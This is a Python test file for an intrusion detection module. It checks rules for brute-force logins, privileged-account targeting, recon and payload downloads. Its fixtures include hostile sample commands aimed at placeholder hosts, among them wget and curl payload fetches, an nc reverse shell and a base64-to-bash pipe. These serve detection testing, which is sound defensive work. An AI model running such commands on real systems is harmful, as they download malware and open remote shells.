"""
Tests for src/detection/rules.py

Verifies each rule triggers on positive input and stays silent on clean input.
Critical: brute-force threshold boundary (4 = no trigger, 5 = trigger).
"""

from datetime import datetime, timedelta
from typing import List

import pytest

from src.detection.rules import (
    rule_brute_force,
    rule_payload_download,
    rule_possible_compromise,
    rule_privileged_user_target,
    rule_recon_behavior,
    rule_suspicious_command,
    run_all_rules,
    get_triggered_rules,
)
from src.parsing.log_parser import NormalizedEvent

ATTACKER_IP = "192.168.10.55"
CLEAN_IP = "10.1.1.10"
BASE_TIME = datetime(2024, 3, 15, 14, 30, 0)


def _failed_login(source_ip: str, username: str, offset_seconds: int = 0) -> NormalizedEvent:
    return NormalizedEvent(
        event_id=f"test-{offset_seconds}",
        timestamp=BASE_TIME + timedelta(seconds=offset_seconds),
        source_ip=source_ip,
        username=username,
        event_type="brute_force_attempt",
        command=None,
        status="failure",
        severity_hint="medium",
        raw_message=f"Failed login {username}",
        metadata={},
    )


def _success_login(source_ip: str, username: str = "root", offset: int = 300) -> NormalizedEvent:
    return NormalizedEvent(
        event_id=f"success-{offset}",
        timestamp=BASE_TIME + timedelta(seconds=offset),
        source_ip=source_ip,
        username=username,
        event_type="ssh_login_success",
        command=None,
        status="success",
        severity_hint="low",
        raw_message=f"Successful login {username}",
        metadata={},
    )


def _command(source_ip: str, cmd: str, offset: int = 400) -> NormalizedEvent:
    return NormalizedEvent(
        event_id=f"cmd-{offset}",
        timestamp=BASE_TIME + timedelta(seconds=offset),
        source_ip=source_ip,
        username="root",
        event_type="command_exec",
        command=cmd,
        status="success",
        severity_hint="high",
        raw_message=f"Command: {cmd}",
        metadata={},
    )


class TestBruteForceRule:
    def _make_failures(self, n: int, ip: str = ATTACKER_IP) -> List[NormalizedEvent]:
        return [_failed_login(ip, "root", i * 30) for i in range(n)]

    def test_triggers_at_threshold(self):
        events = self._make_failures(5)
        result = rule_brute_force(events, ATTACKER_IP, threshold=5, window_minutes=5)
        assert result.triggered is True
        assert result.severity == "High"

    def test_does_not_trigger_below_threshold(self):
        events = self._make_failures(4)
        result = rule_brute_force(events, ATTACKER_IP, threshold=5, window_minutes=5)
        assert result.triggered is False

    def test_does_not_trigger_for_clean_ip(self):
        events = self._make_failures(10, ip=ATTACKER_IP)
        result = rule_brute_force(events, CLEAN_IP, threshold=5)
        assert result.triggered is False

    def test_events_spread_outside_window_no_trigger(self):
        # 5 failures but 15 minutes apart → no 5-in-5-min window
        events = [_failed_login(ATTACKER_IP, "root", i * 900) for i in range(5)]
        result = rule_brute_force(events, ATTACKER_IP, threshold=5, window_minutes=5)
        assert result.triggered is False


class TestPrivilegedUserRule:
    def test_triggers_on_root_target(self):
        events = [_failed_login(ATTACKER_IP, "root")]
        result = rule_privileged_user_target(events, ATTACKER_IP)
        assert result.triggered is True

    def test_triggers_on_admin_target(self):
        events = [_failed_login(ATTACKER_IP, "admin")]
        result = rule_privileged_user_target(events, ATTACKER_IP)
        assert result.triggered is True

    def test_does_not_trigger_on_regular_user(self):
        events = [_failed_login(ATTACKER_IP, "alice")]
        result = rule_privileged_user_target(events, ATTACKER_IP)
        assert result.triggered is False

    def test_does_not_trigger_for_different_ip(self):
        events = [_failed_login(ATTACKER_IP, "root")]
        result = rule_privileged_user_target(events, CLEAN_IP)
        assert result.triggered is False


class TestSuspiciousCommandRule:
    def test_wget_triggers(self):
        events = [_command(ATTACKER_IP, "wget http://evil-c2.test/payload.sh")]
        result = rule_suspicious_command(events, ATTACKER_IP)
        assert result.triggered is True

    def test_nc_reverse_shell_triggers(self):
        events = [_command(ATTACKER_IP, "nc -e /bin/sh evil-c2.test 4444")]
        result = rule_suspicious_command(events, ATTACKER_IP)
        assert result.triggered is True

    def test_base64_decode_triggers(self):
        events = [_command(ATTACKER_IP, "echo YmFzaA== | base64 -d | bash")]
        result = rule_suspicious_command(events, ATTACKER_IP)
        assert result.triggered is True

    def test_normal_command_no_trigger(self):
        events = [_command(ATTACKER_IP, "ls -la")]
        result = rule_suspicious_command(events, ATTACKER_IP)
        assert result.triggered is False


class TestPayloadDownloadRule:
    def test_wget_sh_triggers(self):
        events = [_command(ATTACKER_IP, "wget http://malware-host.test/payload.sh")]
        result = rule_payload_download(events, ATTACKER_IP)
        assert result.triggered is True

    def test_curl_elf_triggers(self):
        events = [_command(ATTACKER_IP, "curl -O http://evil-c2.test/backdoor.elf")]
        result = rule_payload_download(events, ATTACKER_IP)
        assert result.triggered is True

    def test_wget_to_legitimate_domain_no_trigger(self):
        events = [_command(ATTACKER_IP, "wget https://example.com/file.txt")]
        result = rule_payload_download(events, ATTACKER_IP)
        assert result.triggered is False


class TestReconRule:
    def test_post_login_id_command_triggers(self):
        events = [
            _success_login(ATTACKER_IP),
            _command(ATTACKER_IP, "id", offset=310),
            _command(ATTACKER_IP, "whoami", offset=315),
        ]
        result = rule_recon_behavior(events, ATTACKER_IP)
        assert result.triggered is True

    def test_no_post_login_commands_no_trigger(self):
        events = [_failed_login(ATTACKER_IP, "root")]
        result = rule_recon_behavior(events, ATTACKER_IP)
        assert result.triggered is False


class TestPossibleCompromiseRule:
    def test_full_chain_triggers(self):
        events = [
            _failed_login(ATTACKER_IP, "root", 0),
            _failed_login(ATTACKER_IP, "admin", 30),
            _success_login(ATTACKER_IP, "root", 300),
            _command(ATTACKER_IP, "wget http://evil-c2.test/payload.sh", 400),
        ]
        result = rule_possible_compromise(events, ATTACKER_IP)
        assert result.triggered is True
        assert result.severity == "Critical"

    def test_success_without_failure_no_trigger(self):
        events = [
            _success_login(ATTACKER_IP, "root"),
            _command(ATTACKER_IP, "wget http://evil-c2.test/payload.sh"),
        ]
        result = rule_possible_compromise(events, ATTACKER_IP)
        assert result.triggered is False

    def test_failure_and_success_no_suspicious_cmd_no_trigger(self):
        events = [
            _failed_login(ATTACKER_IP, "root"),
            _success_login(ATTACKER_IP, "root"),
            _command(ATTACKER_IP, "ls -la"),
        ]
        result = rule_possible_compromise(events, ATTACKER_IP)
        assert result.triggered is False


class TestRunAllRules:
    def test_returns_six_results(self):
        events = [_failed_login(ATTACKER_IP, "root")]
        results = run_all_rules(events, ATTACKER_IP)
        assert len(results) == 6

    def test_get_triggered_rules_filters_correctly(self):
        events = [
            _failed_login(ATTACKER_IP, "root", 0),
            _failed_login(ATTACKER_IP, "admin", 30),
            _failed_login(ATTACKER_IP, "ubuntu", 60),
            _failed_login(ATTACKER_IP, "pi", 90),
            _failed_login(ATTACKER_IP, "oracle", 120),
            _success_login(ATTACKER_IP, "root", 200),
            _command(ATTACKER_IP, "wget http://evil-c2.test/payload.sh", 300),
        ]
        results = run_all_rules(events, ATTACKER_IP)
        triggered = get_triggered_rules(results)
        assert "RULE_BRUTE_FORCE" in triggered
        assert "RULE_POSSIBLE_COMPROMISE" in triggered
        assert "RULE_PAYLOAD_DOWNLOAD" in triggered
